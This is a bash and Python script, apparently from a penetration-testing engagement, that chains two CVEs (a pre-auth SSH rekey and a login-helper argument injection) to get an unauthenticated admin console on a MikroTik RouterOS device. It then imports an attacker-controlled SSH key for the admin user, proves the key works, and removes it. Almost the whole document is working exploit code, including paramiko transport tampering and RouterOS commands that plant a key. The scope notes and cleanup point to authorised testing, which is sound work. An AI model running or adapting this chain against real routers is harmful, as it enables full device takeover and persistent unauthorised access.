#!/usr/bin/env bash
# MikroTik 10.5.0.1 — unauthenticated full-admin chain (CVE-2026-67279 + CVE-2026-86060)
# -> single throwaway SSH-key insertion -> one BatchMode auth proof -> removal.
#
# Runs inside the Cairn worker container (paramiko + ssh live only in the worker image).
#
# Usage (from the repo root):
#   WORKER=cairn-dispatch-proj_004 bash result/mikrotik_chain.sh
#
# Scope: 10.5.0.1 only. State change: exactly one throwaway ed25519 key
# (cairn-assessment-2026-12-10), removed again at the end.
#
# Proven mechanics (RouterOS 7.23.1):
#   1. /file set <new-name> contents="..."  -> "no such item" (no /file add in 7.23.1)
#   2. /system script export file=cairn.pub  -> creates cairn.pub.rsc (the only working
#      file-creation primitive found; /tool fetch is blocked by device-mode)
#   3. /file set cairn.pub.rsc contents="<pubkey>"  -> raw text write, no header
#   4. /user ssh-keys import public-key-file=cairn.pub.rsc user=admin
#   5. /user ssh-keys remove [find where info~"cairn-assessment-2026-12-10"]

set -euo pipefail

WORKER="${WORKER:-cairn-dispatch-proj_004}"
EVID="/home/kali/workspace/evidence/mikrotik"
KEYNAME="cairn-assessment-2026-12-10"
KEYFILE="$EVID/keys/$KEYNAME"

docker cp "$(dirname "$0")/console.py" "$WORKER:/home/kali/workspace/console.py"

docker exec -i "$WORKER" bash -s -- "$EVID" "$KEYFILE" "$KEYNAME" <<'OUTER'
set -euo pipefail
EVID="$1"; KEYFILE="$2"; KEYNAME="$3"
mkdir -p "$EVID/keys"
[ -f "$KEYFILE" ] || ssh-keygen -t ed25519 -N '' -C "$KEYNAME" -f "$KEYFILE" >/dev/null
PUB="$(cat "$KEYFILE.pub")"

python3 - "$EVID" "$PUB" "$KEYNAME" <<'PY' | tee "$EVID/chain_run.txt"
import socket, time, re, sys
import paramiko

EVID, PUB, KEYNAME = sys.argv[1], sys.argv[2], sys.argv[3]
HOST, PORT = "10.5.0.1", 2222
identity, mask, veof = b"0", b"4294967295", b"\x04"

def admin_console():
    """CVE-2026-67279 (pre-auth rekey) + CVE-2026-86060 (login-helper arg injection)."""
    s = socket.create_connection((HOST, PORT), timeout=10)
    t = paramiko.Transport(s)
    t.banner_timeout = t.auth_timeout = t.channel_timeout = 10
    t.completion_event = None
    t.start_client(timeout=10)
    try:
        t.auth_password("-2", "x")          # username '-2' -> fd-2 policy frame
    except Exception as e:
        print("[1] auth_password('-2') ->", type(e).__name__)
    t.renegotiate_keys()                    # pre-auth rekey bypasses the userauth gate
    print("[2] rekey OK")
    try:
        t.is_authenticated = lambda: True
    except Exception:
        pass
    chan = t.open_session(timeout=10)
    chan.get_pty(term="vt100", width=200, height=50)
    chan.invoke_shell()
    time.sleep(0.6)
    chan.send(identity + b"\x00" + mask + b"\x00" + veof + veof)  # identity=0, mask=all bits
    buf = b""; end = time.time() + 12
    while time.time() < end:
        if chan.recv_ready():
            buf += chan.recv(65536)
            if b"\x1b[6n" in buf:            # cursor-position query -> answer
                chan.send(b"\x1b[24;80R")
                buf = buf.replace(b"\x1b[6n", b"", 1)
            if b"] >" in buf:
                break
        time.sleep(0.02)
    print("[3] prompt:", b"] >" in buf)
    return t, chan

def run(chan, cmd, settle=1.2, tmo=18):
    chan.send(cmd.encode() + b"\r")
    b = b""; end = time.time() + tmo
    while time.time() < end:
        if chan.recv_ready():
            b += chan.recv(65536)
            if b"] >" in b:
                break
        time.sleep(0.02)
    time.sleep(settle)
    while chan.recv_ready():
        b += chan.recv(65536)
    x = re.sub(r"\x1b\[[0-9;?]*[a-zA-Z]|\x1bZ", "", b.decode(errors="replace"))
    print("\n$ %s\n%s" % (cmd, x))
    return x

t, chan = admin_console()
run(chan, "/system resource print")
run(chan, "/user print detail")
run(chan, "/user ssh-keys print detail")
# step 2: create the file (only working primitive in 7.23.1)
run(chan, "/system script export file=cairn.pub")
run(chan, '/file print detail where name="cairn.pub.rsc"')
# step 3: raw text write
run(chan, '/file set cairn.pub.rsc contents="%s"' % PUB)
run(chan, '/file print detail where name="cairn.pub.rsc"')
# step 4: import
run(chan, "/user ssh-keys import public-key-file=cairn.pub.rsc user=admin")
run(chan, "/user ssh-keys print detail")
t.close()
PY

echo
echo "===== SSH PROOF: BatchMode=yes, one auth attempt, NO remote command ====="
# no command is issued: stdin is closed right after the auth handshake, so the
# client authenticates and exits (exit status 0) without running anything.
set +e
ssh -v -o BatchMode=yes -o IdentitiesOnly=yes -o StrictHostKeyChecking=accept-new \
    -o UserKnownHostsFile="$EVID/known_hosts" -o ConnectTimeout=10 \
    -i "$KEYFILE" -p 2222 admin@10.5.0.1 < /dev/null 2>&1 \
  | grep -Ei "Authenticating|Offering public key|Server accepts key|Authenticated to|Permission denied|Exit status"
ssh_status=${PIPESTATUS[0]}
set -e
echo "ssh exit status: $ssh_status"

echo
echo "===== REMOVAL ====="
python3 - "$EVID" "$KEYNAME" <<'PY' | tee -a "$EVID/chain_run.txt"
import socket, time, re, sys
import paramiko
EVID, KEYNAME = sys.argv[1], sys.argv[2]
HOST, PORT = "10.5.0.1", 2222
identity, mask, veof = b"0", b"4294967295", b"\x04"
s = socket.create_connection((HOST, PORT), timeout=10)
t = paramiko.Transport(s); t.banner_timeout = t.auth_timeout = t.channel_timeout = 10
t.completion_event = None; t.start_client(timeout=10)
try: t.auth_password("-2", "x")
except Exception: pass
t.renegotiate_keys()
try: t.is_authenticated = lambda: True
except Exception: pass
chan = t.open_session(timeout=10); chan.get_pty(term="vt100", width=200, height=50)
chan.invoke_shell(); time.sleep(0.6)
chan.send(identity + b"\x00" + mask + b"\x00" + veof + veof)
buf = b""; end = time.time() + 12
while time.time() < end:
    if chan.recv_ready():
        buf += chan.recv(65536)
        if b"\x1b[6n" in buf:
            chan.send(b"\x1b[24;80R"); buf = buf.replace(b"\x1b[6n", b"", 1)
        if b"] >" in buf: break
    time.sleep(0.02)
def run(chan, cmd, settle=1.2, tmo=18):
    chan.send(cmd.encode() + b"\r"); b = b""; end = time.time() + tmo
    while time.time() < end:
        if chan.recv_ready():
            b += chan.recv(65536)
            if b"] >" in b: break
        time.sleep(0.02)
    time.sleep(settle)
    while chan.recv_ready(): b += chan.recv(65536)
    x = re.sub(r"\x1b\[[0-9;?]*[a-zA-Z]|\x1bZ", "", b.decode(errors="replace"))
    print("\n$ %s\n%s" % (cmd, x)); return x
run(chan, '/user ssh-keys remove [find where info~"%s"]' % KEYNAME)
run(chan, "/user ssh-keys print detail")
run(chan, '/file remove cairn.pub.rsc')
run(chan, "/file print")
run(chan, "/system resource print")
t.close()
PY

echo
echo "===== evidence ====="
sha256sum "$EVID/chain_run.txt" "$KEYFILE.pub"
ls -l "$EVID/chain_run.txt" "$KEYFILE.pub"
OUTER
